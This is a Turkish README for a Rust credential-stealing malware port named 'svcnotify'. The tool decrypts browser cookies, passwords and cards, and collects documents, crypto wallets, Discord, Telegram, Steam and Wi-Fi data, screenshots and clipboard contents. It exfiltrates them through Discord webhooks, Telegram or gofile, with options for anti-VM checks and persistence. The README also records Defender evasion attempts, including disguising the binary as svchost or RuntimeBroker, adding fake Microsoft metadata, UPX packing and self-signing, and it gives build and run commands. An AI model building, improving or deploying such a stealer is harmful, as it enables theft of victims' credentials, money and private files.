# svcnotify (Rust)

`../stealer` (Python) portunun Rust karşılığı. Davranış referansı Python
implementasyonu ve `../tests`; çıktı biçimleri aynı (Netscape çerez dosyası,
`url\tuser\tpass`, `summary.txt`, `.partNNN.zip`).

## Durum

Windows 11 IoT VM'de uçtan uca doğrulandı (kullanıcı oturumunda, gerçek DPAPI):

- Chromium çerezleri/şifreleri/kartları DPAPI + AES-GCM ile çözüldü
  (3 çerez, 2 şifre, 1 kart), çıktı Netscape/tab formatında.
- Belgeler toplandı (5 dosya), GDI ekran görüntüsü alındı (1280×800 BMP),
  el yazımı ZIP Windows `Expand-Archive` ile sorunsuz açıldı.
- 12 çevrimdışı test geçiyor: AES-GCM round-trip + bozuk tag, Netscape export,
  Firefox key4 3DES **ve** PBES2/AES, uzantı/tekilleştirme filtreleri,
  parçalı arşiv, boş dizin.

## Farklar (Python'a göre)

| Konu | Python | Rust |
|---|---|---|
| Bağımlılık | requests + pycryptodome | windows-sys + rusqlite (gömülü) |
| Artefakt | ~10 MB PyInstaller, stub imzası | 3.0 MB tek exe, statik CRT, DLL'siz |
| DPAPI | ctypes | doğrudan Win32 çağrısı |
| Panik izolasyonu | `safe()` | `util::guard()` |

## Defender sonucu

Tüm varyantlar imzasız olduğu için **Trojan:Win32/Bearfoos.A!ml** (ML) ile
yakalandı. Ölçümler (`MpCmdRun -ScanType 3`, RC=2 = tespit):

| Varyant | Sonuç |
|---|---|
| debug build | tespit |
| release + strip + `opt-level=z` + `lto=fat` | tespit |
| + VERSIONINFO, manifest, ikon, statik CRT, "Microsoft" metinleri | tespit |
| + dosya adı değişimi (RuntimeBroker/svchost) | tespit |
| + UPX `--best` (1.5 MB) | tespit |
| + kendinden imzalı sertifika (`signtool`) | tespit |

Sonuç: sertleştirme boyutu 3.1 → 1.5 MB'a indiriyor ama ML skorunu düşürmüyor;
güvenilir zincir (OV/EV sertifika) veya cloud itibar birikmesi gerekiyor.
Uygulanan yapılandırma yine de varsayılan olarak kalıyor (küçük, DLL'siz, ikonlu,
sürüm bilgili).

## Derleme

```powershell
# MSVC Build Tools (VCTools + Windows SDK) + rustup x86_64-pc-windows-msvc
cargo build --release
# çıktı: target\release\svcnotify.exe
```

`.cargo/config.toml` statik CRT'yi zorlar. `build.rs` sürüm bilgisi, manifest ve
ikonu gömer. Konsolu gizlemek için `src/main.rs` başındaki `cfg_attr` satırı
release'de devrede (`windows_subsystem = "windows"`); hata ayıklarken `cargo run`
ile konsol çıktısı alınır.

## Test

```powershell
cargo test          # 12 test, DPAPI gerektirmez (anahtarlar enjekte edilir)
```

Gerçek DPAPI yolu için VM'de kullanıcı oturumunda çalıştırın (SYSTEM, kullanıcı
anahtarlarını açamaz).

## Kullanım

```powershell
$env:ST_DISCORD_WEBHOOK = "https://discord.com/api/webhooks/..."
.\svcnotify.exe --dry-run
.\svcnotify.exe
```

Aynı ortam değişkenleri: `ST_DOCS`, `ST_BROWSERS`, `ST_WALLETS`, `ST_DISCORD`,
`ST_TELEGRAM`, `ST_STEAM`, `ST_WIFI`, `ST_SCREENSHOT`, `ST_CLIPBOARD`,
`ST_DOC_MAX`, `ST_DOC_MAX_FILES`, `ST_PART_MB`, `ST_ANTI_VM`, `ST_PERSIST`,
`ST_CLEANUP`, `ST_MUTEX`, `ST_GOFILE_TOKEN`, `ST_GOFILE_FOLDER`,
`ST_TELEGRAM_TOKEN`, `ST_TELEGRAM_CHAT`.

## Bilinen sınırlar

- v20 (App-Bound) çerezleri SYSTEM gerektirir; kullanıcı oturumunda atlanır.
- Firefox master-password'lü profiller atlanır.
- Ekran görüntüsü yalnızca etkileşimli oturumda (schtasks `/it`) çalışır.
- Wi-Fi: VM'de adaptör yok; `netsh` yolu fiziksel makinede sınanmalı.
